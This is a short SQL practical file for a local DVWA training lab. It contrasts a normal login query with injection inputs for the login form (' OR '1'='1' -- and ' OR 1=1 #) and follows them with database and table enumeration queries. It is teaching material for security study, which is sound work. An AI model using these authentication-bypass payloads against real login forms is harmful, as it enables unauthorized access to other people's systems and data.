-- SQL Injection Practical
-- Use only in a local DVWA lab.

-- Normal SQL Query
SELECT * FROM users
WHERE username = 'admin'
AND password = 'admin123';

-- SQL Injection Demonstration
-- Test inputs in DVWA login form:

-- Username:
' OR '1'='1' --

-- Password:
anything

-- Another Test Input:
' OR 1=1 #

-- Basic SQL Query
SELECT * FROM users;

-- Display Database
SELECT DATABASE();

-- Display Tables
SHOW TABLES;
